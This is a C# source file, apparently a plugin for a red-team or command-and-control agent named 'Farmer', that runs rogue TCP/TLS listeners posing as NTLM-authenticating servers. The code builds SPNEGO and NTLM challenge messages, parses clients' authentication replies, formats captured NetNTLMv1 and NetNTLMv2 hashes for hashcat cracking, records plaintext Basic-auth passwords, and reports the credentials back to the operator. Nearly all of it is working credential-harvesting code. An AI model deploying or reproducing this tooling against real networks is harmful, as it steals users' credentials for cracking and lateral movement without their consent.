using System.Buffers.Binary;
using System.Globalization;
using System.Net;
using System.Net.Security;
using System.Net.Sockets;
using System.Security.Authentication;
using System.Security.Cryptography;
using System.Security.Cryptography.X509Certificates;
using System.Text;
using System.Text.Json;
using System.Text.Json.Serialization;
using Agent.Interfaces;
using Agent.Models;

namespace Agent.Capture
{
    public sealed class FarmerEventOutput
    {
        [JsonPropertyName("event")]
        public string Event { get; set; } = string.Empty;

        [JsonPropertyName("port")]
        [JsonIgnore(Condition = JsonIgnoreCondition.WhenWritingNull)]
        public int? Port { get; set; }

        [JsonPropertyName("hash")]
        [JsonIgnore(Condition = JsonIgnoreCondition.WhenWritingNull)]
        public string? Hash { get; set; }

        [JsonPropertyName("error")]
        [JsonIgnore(Condition = JsonIgnoreCondition.WhenWritingNull)]
        public string? Error { get; set; }

        [JsonPropertyName("tls")]
        [JsonIgnore(Condition = JsonIgnoreCondition.WhenWritingNull)]
        public bool? Tls { get; set; }

        [JsonPropertyName("source")]
        [JsonIgnore(Condition = JsonIgnoreCondition.WhenWritingNull)]
        public string? Source { get; set; }

        [JsonPropertyName("user")]
        [JsonIgnore(Condition = JsonIgnoreCondition.WhenWritingNull)]
        public string? User { get; set; }

        [JsonPropertyName("realm")]
        [JsonIgnore(Condition = JsonIgnoreCondition.WhenWritingNull)]
        public string? Realm { get; set; }

        [JsonPropertyName("password")]
        [JsonIgnore(Condition = JsonIgnoreCondition.WhenWritingNull)]
        public string? Password { get; set; }

        [JsonPropertyName("challenge")]
        [JsonIgnore(Condition = JsonIgnoreCondition.WhenWritingNull)]
        public string? Challenge { get; set; }

        [JsonPropertyName("client_challenge")]
        [JsonIgnore(Condition = JsonIgnoreCondition.WhenWritingNull)]
        public string? ClientChallenge { get; set; }

        [JsonPropertyName("timestamp")]
        [JsonIgnore(Condition = JsonIgnoreCondition.WhenWritingNull)]
        public string? Timestamp { get; set; }
    }

    [JsonSourceGenerationOptions(WriteIndented = false)]
    [JsonSerializable(typeof(FarmerEventOutput))]
    internal partial class FarmerJsonContext : JsonSerializerContext
    {
    }

    public sealed class NtlmCapture
    {
        public string User { get; set; } = string.Empty;
        public string Realm { get; set; } = string.Empty;
        public string Hash { get; set; } = string.Empty;
        public string Challenge { get; set; } = string.Empty;
        public string ClientChallenge { get; set; } = string.Empty;
        public string Timestamp { get; set; } = string.Empty;
    }

    // Minimal DER/SPNEGO helpers shared by the capture listeners.
    internal static class Spnego
    {
        private static readonly byte[] NtlmMechanism = { 0x2B, 0x06, 0x01, 0x05, 0x05, 0x02 };
        private static readonly byte[] KerberosMechanism = { 0x2B, 0x06, 0x01, 0x05, 0x02 };

        public static byte[] Build(byte tag, params byte[][] content)
        {
            var body = new MemoryStream();
            foreach (byte[] part in content)
            {
                body.Write(part);
            }

            byte[] payload = body.ToArray();
            var result = new MemoryStream();
            result.WriteByte(tag);
            WriteLength(result, payload.Length);
            result.Write(payload);
            return result.ToArray();
        }

        public static byte[] Integer(int value)
        {
            var result = new MemoryStream();
            result.WriteByte(0x02);
            Span<byte> be = stackalloc byte[4];
            BinaryPrimitives.WriteInt32BigEndian(be, value);
            int first = 0;
            while (first < 3 && be[first] == 0 && (be[first + 1] & 0x80) == 0)
            {
                first++;
            }

            WriteLength(result, 4 - first);
            result.Write(be[first..]);
            return result.ToArray();
        }

        // Returns the NTLM message inside a SPNEGO token, or the token itself when it is raw NTLMSSP.
        public static byte[]? FindNtlm(byte[] blob)
        {
            for (int i = 0; i <= blob.Length - 8; i++)
            {
                if (blob[i] == 'N' && blob[i + 1] == 'T' && blob[i + 2] == 'L' && blob[i + 3] == 'M'
                    && blob[i + 4] == 'S' && blob[i + 5] == 'S' && blob[i + 6] == 'P' && blob[i + 7] == 0)
                {
                    return blob[i..];
                }
            }

            return null;
        }

        public static byte[] NegTokenInit(byte[] ntlmNegotiate)
        {
            byte[] mechTypes = Build(0xA0, Build(0x30,
                Build(0x06, KerberosMechanism),
                Build(0x06, NtlmMechanism)));
            byte[] mechToken = Build(0xA2, Build(0x04, ntlmNegotiate));
            return Build(0xA1, Build(0x30, mechTypes, mechToken));
        }

        public static byte[] NegTokenResp(byte negState, byte[]? token, bool includeMech)
        {
            byte[] state = { 0xA0, 0x03, 0x0A, 0x01, negState };
            if (token is null && !includeMech)
            {
                return Build(0xA1, Build(0x30, state));
            }

            byte[] mech = includeMech ? Build(0xA1, Build(0x06, NtlmMechanism)) : Array.Empty<byte>();
            byte[] responseToken = token is null ? Array.Empty<byte>() : Build(0xA2, Build(0x04, token));
            return Build(0xA1, Build(0x30, state, mech, responseToken));
        }

        private static void WriteLength(Stream stream, int length)
        {
            if (length < 0x80)
            {
                stream.WriteByte((byte)length);
                return;
            }

            Span<byte> be = stackalloc byte[4];
            BinaryPrimitives.WriteInt32BigEndian(be, length);
            int first = 0;
            while (be[first] == 0)
            {
                first++;
            }

            stream.WriteByte((byte)(0x80 | (4 - first)));
            stream.Write(be[first..]);
        }
    }

    // One NTLM handshake for a single connection: takes the client's tokens and builds the replies.
    internal sealed class NtlmExchange
    {
        private const uint NegotiateFlags = 0xE2088205U;
        private readonly byte[] _challenge = new byte[8];
        private bool _challengeSent;

        public int TokenType(byte[] token)
        {
            if (token.Length < 12
                || token[0] != 'N' || token[1] != 'T' || token[2] != 'L' || token[3] != 'M'
                || token[4] != 'S' || token[5] != 'S' || token[6] != 'P' || token[7] != 0)
            {
                return 0;
            }

            return (int)BinaryPrimitives.ReadInt32LittleEndian(token.AsSpan(8));
        }

        // Returns the token to send back to the client (the challenge), or null.
        public byte[]? Handle(byte[] token, out NtlmCapture? capture)
        {
            capture = null;
            switch (TokenType(token))
            {
                case 1:
                    RandomNumberGenerator.Fill(_challenge);
                    _challengeSent = true;
                    return ChallengeMessage(_challenge);
                case 3:
                    capture = ParseAuthenticate(token);
                    return null;
                default:
                    return null;
            }
        }

        public static byte[] NegotiateMessage()
        {
            var message = new byte[32];
            "NTLMSSP\0"u8.CopyTo(message);
            BinaryPrimitives.WriteInt32LittleEndian(message.AsSpan(8), 1);
            BinaryPrimitives.WriteUInt32LittleEndian(message.AsSpan(12), NegotiateFlags);
            BinaryPrimitives.WriteInt16LittleEndian(message.AsSpan(16), 0);
            BinaryPrimitives.WriteInt16LittleEndian(message.AsSpan(18), 0);
            BinaryPrimitives.WriteInt32LittleEndian(message.AsSpan(20), 32);
            BinaryPrimitives.WriteInt16LittleEndian(message.AsSpan(24), 0);
            BinaryPrimitives.WriteInt16LittleEndian(message.AsSpan(26), 0);
            BinaryPrimitives.WriteInt32LittleEndian(message.AsSpan(28), 32);
            return message;
        }

        private const int ChallengeHeaderSize = 56;

        private static byte[] ChallengeMessage(byte[] challenge)
        {
            byte[] targetName = Encoding.Unicode.GetBytes("SMB-TOOLKIT");
            var message = new byte[ChallengeHeaderSize + targetName.Length];
            "NTLMSSP\0"u8.CopyTo(message);
            BinaryPrimitives.WriteInt32LittleEndian(message.AsSpan(8), 2);
            BinaryPrimitives.WriteUInt16LittleEndian(message.AsSpan(12), (ushort)targetName.Length);
            BinaryPrimitives.WriteUInt16LittleEndian(message.AsSpan(14), (ushort)targetName.Length);
            BinaryPrimitives.WriteUInt32LittleEndian(message.AsSpan(16), ChallengeHeaderSize);
            BinaryPrimitives.WriteUInt32LittleEndian(message.AsSpan(20), NegotiateFlags);
            challenge.CopyTo(message, 24);
            // Bytes 32..39 are Reserved (0). TargetInfo (40..47) is empty with offset just past TargetName.
            BinaryPrimitives.WriteUInt32LittleEndian(message.AsSpan(44), (uint)(ChallengeHeaderSize + targetName.Length));
            // Bytes 48..55 are Version (required when NTLMSSP_NEGOTIATE_VERSION is set).
            message[48] = 6;
            message[49] = 1;
            message[55] = 15;
            targetName.CopyTo(message, ChallengeHeaderSize);
            return message;
        }

        private static byte[] SecurityBuffer(byte[] message, int lengthOffset)
        {
            if (lengthOffset + 8 > message.Length)
            {
                return Array.Empty<byte>();
            }

            int length = BinaryPrimitives.ReadUInt16LittleEndian(message.AsSpan(lengthOffset));
            uint offset = BinaryPrimitives.ReadUInt32LittleEndian(message.AsSpan(lengthOffset + 4));
            if (offset > (uint)message.Length || length > message.Length - (int)offset)
            {
                return Array.Empty<byte>();
            }

            return message[(int)offset..((int)offset + length)];
        }

        private string ChallengeHex() => _challengeSent ? Convert.ToHexString(_challenge) : "0000000000000000";

        // Some bits of this are borrowed from GetNTLM internal tool by xpn
        private NtlmCapture? ParseAuthenticate(byte[] NTLM)
        {
            if (NTLM.Length < 44)
            {
                return null;
            }

            byte[] LMHash = SecurityBuffer(NTLM, 12);
            byte[] NTHash = SecurityBuffer(NTLM, 20);
            byte[] Domain = SecurityBuffer(NTLM, 28);
            byte[] User = SecurityBuffer(NTLM, 36);
            byte[] HostName = SecurityBuffer(NTLM, 44);
            if (NTHash.Length == 0)
            {  // Anonymous authentication, nothing to capture
                return null;
            }

            var capture = new NtlmCapture { User = Encoding.Unicode.GetString(User) };
            if (NTHash.Length == 24)
            {  // NTLMv1 / NTLMv1+ESS: hashcat mode 5500 (always uses the server challenge)
                capture.Realm = Encoding.Unicode.GetString(HostName);
                capture.Challenge = ChallengeHex();
                capture.Hash = $"{capture.User}::{capture.Realm}:{Convert.ToHexString(LMHash)}:{Convert.ToHexString(NTHash)}:{capture.Challenge}";
                return capture;
            }

            if (NTHash.Length < 16)
            {
                return null;
            }

            // NTLMv2: hashcat mode 5600
            capture.Realm = Encoding.Unicode.GetString(Domain);
            capture.Challenge = ChallengeHex();
            capture.Hash = $"{capture.User}::{capture.Realm}:{capture.Challenge}:{Convert.ToHexString(NTHash, 0, 16)}:{Convert.ToHexString(NTHash, 16, NTHash.Length - 16)}";
            if (NTHash.Length >= 40 && NTHash[20] == 0 && NTHash[21] == 0 && NTHash[22] == 0 && NTHash[23] == 0)
            {
                capture.ClientChallenge = Convert.ToHexString(NTHash, 32, 8);
                long fileTime = BinaryPrimitives.ReadInt64LittleEndian(NTHash.AsSpan(24));
                if (fileTime >= 0 && fileTime <= DateTime.MaxValue.ToFileTimeUtc())
                {
                    capture.Timestamp = DateTime.FromFileTimeUtc(fileTime)
                        .ToString("yyyy-MM-dd HH:mm:ss", System.Globalization.CultureInfo.InvariantCulture);
                }
            }

            return capture;
        }
    }

    internal static class CaptureCertificate
    {
        // Uses the certificate with the given thumbprint from the personal store, or makes a self-signed one.
        public static X509Certificate2 Load(string? thumbprint)
        {
            if (!string.IsNullOrWhiteSpace(thumbprint))
            {
                thumbprint = thumbprint.Trim();
                foreach (StoreLocation location in new[] { StoreLocation.CurrentUser, StoreLocation.LocalMachine })
                {
                    using var store = new X509Store(StoreName.My, location);
                    store.Open(OpenFlags.ReadOnly);
                    foreach (X509Certificate2 match in store.Certificates.Find(X509FindType.FindByThumbprint, thumbprint, false))
                    {
                        if (match.HasPrivateKey)
                        {
                            return match;
                        }
                    }
                }

                throw new InvalidOperationException($"No certificate with a private key was found for thumbprint {thumbprint}.");
            }

            using RSA rsa = RSA.Create(2048);
            var request = new CertificateRequest($"CN={Environment.MachineName}", rsa, HashAlgorithmName.SHA256, RSASignaturePadding.Pkcs1);
            using X509Certificate2 created = request.CreateSelfSigned(DateTimeOffset.UtcNow.AddDays(-1), DateTimeOffset.UtcNow.AddYears(1));
            // Re-import so the private key is persisted, which SslStream needs on Windows.
            return X509CertificateLoader.LoadPkcs12(created.Export(X509ContentType.Pfx), null);
        }
    }

    // TCP accept loop and event reporting shared by the capture listeners.
    public abstract class CaptureListener
    {
        private static readonly TimeSpan ClientTimeout = TimeSpan.FromMinutes(2);
        private static readonly TimeSpan ReadTimeout = TimeSpan.FromSeconds(15);
        private readonly HashSet<string> _seen = new(StringComparer.Ordinal);
        private readonly Action? _onStopped;
        private X509Certificate2? _certificate;
        private TcpListener? _listener;
        private CancellationTokenSource? _stopCts;
        protected volatile bool _stopping;
        protected ILogger logger { get; set; }
        protected IMessageManager messageManager { get; set; }
        protected string task_id { get; set; }
        public int ListeningPort { get; private set; }

        protected CaptureListener(ILogger logger, IMessageManager manager, string task_id, Action? onStopped, X509Certificate2? certificate)
        {
            this.logger = logger;
            this.messageManager = manager;
            this.task_id = task_id;
            this._onStopped = onStopped;
            this._certificate = certificate;
        }

        public bool Tls => _certificate is not null;

        public void Initialize(int port)
        {
            _stopping = false;
            _stopCts?.Dispose();
            _stopCts = new CancellationTokenSource();
            var listener = new TcpListener(IPAddress.Any, port);
            listener.Start();
            _listener = listener;
            ListeningPort = ((IPEndPoint)listener.LocalEndpoint).Port;

            ThreadPool.QueueUserWorkItem(this.ListenerWorker, null);
        }

        public void Stop()
        {
            _stopping = true;
            TcpListener? listener = Interlocked.Exchange(ref _listener, null);
            listener?.Stop();
            try
            {
                _stopCts?.Cancel();
            }
            catch (ObjectDisposedException)
            {
            }

            // If Initialize never started the worker, dispose the certificate here; otherwise ListenerWorker disposes it.
            if (listener is null)
            {
                Interlocked.Exchange(ref _certificate, null)?.Dispose();
            }
        }

        private void ListenerWorker(object? token)
        {
            bool errored = false;
            try
            {
                while (!_stopping)
                {
                    TcpListener? listener = Volatile.Read(ref _listener);
                    if (listener is null)
                    {
                        break;
                    }

                    try
                    {
                        var client = listener.AcceptTcpClient();
                        ThreadPool.QueueUserWorkItem(this.HandleClientWorker, client);
                    }
                    catch (Exception e)
                    {
                        if (_stopping || e is ObjectDisposedException || e.ToString().Contains("WSACancelBlockingCall"))
                        {
                            break;
                        }

                        errored = true;
                        this.messageManager.WriteNdJson(
                            this.task_id,
                            new ErrorOutput { Error = e.Message, Code = "listener_error" },
                            StructuredOutputJsonContext.Default.ErrorOutput,
                            completed: true,
                            status: "error");
                        break;
                    }
                }
            }
            finally
            {
                try
                {
                    if (!errored)
                    {
                        this.ReportEvent(new FarmerEventOutput { Event = "stopped", Port = ListeningPort });
                        this.messageManager.WriteComplete(this.task_id);
                    }
                }
                finally
                {
                    Interlocked.Exchange(ref _certificate, null)?.Dispose();
                    _onStopped?.Invoke();
                }
            }
        }

        protected abstract Task HandleClientAsync(Stream stream, string remote, CancellationToken cancellationToken);

        private void HandleClientWorker(object? token)
        {
            if (token is not TcpClient client)
            {
                return;
            }

            try
            {
                using (client)
                {
                    client.ReceiveTimeout = (int)ReadTimeout.TotalMilliseconds;
                    client.SendTimeout = (int)ReadTimeout.TotalMilliseconds;
                    string remote = (client.Client.RemoteEndPoint as IPEndPoint)?.Address.ToString() ?? string.Empty;
                    Stream stream = client.GetStream();
                    SslStream? tls = null;
                    try
                    {
                        X509Certificate2? certificate = Volatile.Read(ref _certificate);
                        if (certificate is not null)
                        {
                            tls = new SslStream(stream, false);
                            tls.AuthenticateAsServer(certificate, false, SslProtocols.None, false);
                            stream = tls;
                        }

                        CancellationToken stopToken = _stopCts?.Token ?? CancellationToken.None;
                        using var cts = CancellationTokenSource.CreateLinkedTokenSource(stopToken);
                        cts.CancelAfter(ClientTimeout);

                        Task handling = Task.Run(() => HandleClientAsync(stream, remote, cts.Token), cts.Token);
                        if (handling.Wait(ClientTimeout))
                        {
                            handling.GetAwaiter().GetResult();
                        }
                        else
                        {
                            cts.Cancel();
                        }
                    }
                    finally
                    {
                        tls?.Dispose();
                    }

                    CloseClient(client);
                }
            }
            catch (Exception e)
            {
                if (_stopping || e is ObjectDisposedException or OperationCanceledException || e.ToString().Contains("WSACancelBlockingCall"))
                {
                    return;
                }

                this.ReportEvent(new FarmerEventOutput { Event = "error", Error = e.Message });
            }
        }

        protected static async Task<bool> ReadExactlyAsync(Stream stream, byte[] buffer, int count, CancellationToken cancellationToken = default)
        {
            int total = 0;
            while (total < count)
            {
                using var readCts = CancellationTokenSource.CreateLinkedTokenSource(cancellationToken);
                readCts.CancelAfter(ReadTimeout);
                int read = await stream.ReadAsync(buffer.AsMemory(total, count - total), readCts.Token);
                if (read <= 0)
                {
                    return false;
                }

                total += read;
            }

            return true;
        }

        // Lets the client read everything we sent before the socket is torn down.
        private static void CloseClient(TcpClient client)
        {
            try
            {
                client.Client.Shutdown(SocketShutdown.Send);
                client.ReceiveTimeout = 2000;
                var drain = new byte[1024];
                while (client.GetStream().Read(drain, 0, drain.Length) > 0)
                {
                }
            }
            catch (Exception)
            {
                // The client is gone or timed out, which is all we were waiting for.
            }
        }

        protected void ReportCapture(string source, NtlmCapture? capture, string? user = null, string? password = null)
        {
            // Each connection gets its own challenge, so the same account shows up with a different hash every time.
            string key = capture is not null ? $"{source}|{capture.User}|{capture.Realm}" : $"{source}|{user}|{password}";
            lock (_seen)
            {
                if (!_seen.Add(key))
                {
                    return;
                }
            }

            (string account, string realm) = capture is not null
                ? (capture.User, capture.Realm)
                : SplitUserAndRealm(user);

            string eventName = capture is not null ? "hash_captured" : "credential_captured";
            var eventOutput = new FarmerEventOutput
            {
                Event = eventName,
                Source = source,
                User = capture is not null ? capture.User : account,
                Realm = capture is not null ? capture.Realm : (string.IsNullOrEmpty(realm) ? null : realm),
                Password = password,
                Hash = capture?.Hash,
                Challenge = capture?.Challenge,
                ClientChallenge = string.IsNullOrEmpty(capture?.ClientChallenge) ? null : capture.ClientChallenge,
                Timestamp = string.IsNullOrEmpty(capture?.Timestamp) ? null : capture.Timestamp,
            };

            string ndjsonLine = MessageManagerExtensions.NormalizeNdJsonLine(
                JsonSerializer.Serialize(eventOutput, FarmerJsonContext.Default.FarmerEventOutput)) + "\n";

            ReportedCredential credential = BuildReportedCredential(source, capture, account, realm, password);
            ReportedAlert alert = BuildReportedAlert(source, capture is not null, eventName, account, realm);

            this.messageManager.AddTaskResponse(new CaptureTaskResponse
            {
                task_id = this.task_id,
                user_output = ndjsonLine,
                completed = false,
                status = string.Empty,
                credentials = new List<ReportedCredential> { credential },
                alerts = new List<ReportedAlert> { alert },
            });
        }

        private ReportedCredential BuildReportedCredential(
            string source,
            NtlmCapture? capture,
            string account,
            string realm,
            string? password)
        {
            bool isNtlm = capture is not null;
            string kind = isNtlm ? "NetNTLM hash" : "Basic auth credential";
            string comment = FormatCaptureComment(kind, source, ListeningPort);
            string metadata = JsonSerializer.Serialize(
                new CaptureMetadata
                {
                    Auth = isNtlm ? "ntlm" : "basic",
                    Source = string.IsNullOrWhiteSpace(source) ? null : source,
                    Port = ListeningPort,
                    Challenge = isNtlm && !string.IsNullOrEmpty(capture!.Challenge) ? capture.Challenge : null,
                    ClientChallenge = isNtlm && !string.IsNullOrEmpty(capture!.ClientChallenge) ? capture.ClientChallenge : null,
                    Timestamp = isNtlm && !string.IsNullOrEmpty(capture!.Timestamp) ? capture.Timestamp : null,
                },
                CaptureTaskResponseJsonContext.Default.CaptureMetadata);

            return new ReportedCredential
            {
                CredentialType = isNtlm ? "hash" : "plaintext",
                Account = account,
                Realm = realm,
                Credential = isNtlm ? capture!.Hash : (password ?? string.Empty),
                Comment = comment,
                Metadata = metadata,
            };
        }

        private ReportedAlert BuildReportedAlert(
            string source,
            bool isNtlm,
            string eventName,
            string account,
            string realm)
        {
            string kind = isNtlm ? "NetNTLM hash" : "Basic auth credential";
            string identity = FormatIdentity(account, realm);
            string fromClause = string.IsNullOrWhiteSpace(source) ? string.Empty : $" from {source}";

            return new ReportedAlert
            {
                Source = "farmer",
                Level = "warning",
                SendWebhook = true,
                Alert = $"Farmer captured {kind} for {identity}{fromClause} on port {ListeningPort}",
                WebhookAlert = new Dictionary<string, string>
                {
                    ["event"] = eventName,
                    ["account"] = account,
                    ["realm"] = realm,
                    ["source"] = source,
                    ["port"] = ListeningPort.ToString(CultureInfo.InvariantCulture),
                },
            };
        }

        private static (string Account, string Realm) SplitUserAndRealm(string? rawUser)
        {
            if (string.IsNullOrEmpty(rawUser))
            {
                return (string.Empty, string.Empty);
            }

            int slashIndex = rawUser.IndexOf('\\');
            if (slashIndex > 0 && slashIndex < rawUser.Length - 1)
            {
                return (rawUser[(slashIndex + 1)..], rawUser[..slashIndex]);
            }

            int atIndex = rawUser.IndexOf('@');
            if (atIndex > 0 && atIndex < rawUser.Length - 1)
            {
                return (rawUser[..atIndex], rawUser[(atIndex + 1)..]);
            }

            return (rawUser, string.Empty);
        }

        private static string FormatCaptureComment(string kind, string source, int port) =>
            string.IsNullOrWhiteSpace(source)
                ? $"Captured {kind} via farmer on port {port}"
                : $"Captured {kind} via farmer from {source} on port {port}";

        private static string FormatIdentity(string account, string realm) =>
            string.IsNullOrEmpty(realm) ? account : $"{realm}\\{account}";

        protected void ReportEvent(FarmerEventOutput output)
        {
            this.messageManager.WriteNdJson(this.task_id, output, FarmerJsonContext.Default.FarmerEventOutput);
        }
    }

    // Start/stop toggle shared by the capture plugins: the first run starts the listener, the next one stops it.
    public abstract class CapturePlugin : IPlugin
    {
        public abstract string Name { get; }
        private readonly object _stateLock = new();
        private CaptureListener? farm;
        protected IMessageManager messageManager { get; set; }
        protected ILogger logger { get; set; }
        private bool running = false;

        public CapturePlugin(IMessageManager messageManager, IAgentConfig config, ILogger logger, ITokenManager tokenManager, ISpawner spawner, IPythonManager pythonManager)
        {
            this.messageManager = messageManager;
            this.logger = logger;
        }

        // Builds a listening server, or throws when the arguments or listen setup are invalid.
        protected abstract CaptureListener CreateListener(string parameters, string task_id, Action onStopped);

        public Task Execute(ServerJob job)
        {
            CaptureListener? serverToStop = null;
            int stoppedPort = 0;

            lock (_stateLock)
            {
                if (!running)
                {
                    CaptureListener? newServer = null;
                    try
                    {
                        newServer = this.CreateListener(job.task.parameters, job.task.id, () => OnServerStopped(newServer!));
                        farm = newServer;
                        running = true;
                        string listenerDetail = newServer.Tls
                            ? $"WebDAV listener on port {newServer.ListeningPort} (tls)"
                            : $"WebDAV listener on port {newServer.ListeningPort}";
                        this.messageManager.WriteNdJson(
                            job.task.id,
                            new FarmerEventOutput { Event = "started", Port = newServer.ListeningPort, Tls = newServer.Tls },
                            FarmerJsonContext.Default.FarmerEventOutput,
                            MessageManagerExtensions.CreateEventMap("nl", listenerDetail));
                    }
                    catch (Exception e)
                    {
                        newServer?.Stop();
                        farm = null;
                        running = false;
                        this.messageManager.WriteError(job.task.id, $"Failed to start: {e.Message}", $"{this.Name}_start_error");
                    }

                    return Task.CompletedTask;
                }

                if (farm is null)
                {
                    running = false;
                    this.messageManager.WriteError(job.task.id, $"{this.Name} is not initialized.", "not_initialized");
                    return Task.CompletedTask;
                }

                serverToStop = farm;
                stoppedPort = serverToStop.ListeningPort;
                farm = null;
                running = false;
            }

            serverToStop.Stop();
            this.messageManager.WriteNdJson(
                job.task.id,
                new FarmerEventOutput { Event = "stopped", Port = stoppedPort },
                FarmerJsonContext.Default.FarmerEventOutput);
            this.messageManager.WriteComplete(job.task.id);

            return Task.CompletedTask;
        }

        private void OnServerStopped(CaptureListener stoppedServer)
        {
            lock (_stateLock)
            {
                if (ReferenceEquals(farm, stoppedServer))
                {
                    farm = null;
                    running = false;
                }
            }
        }
    }
}
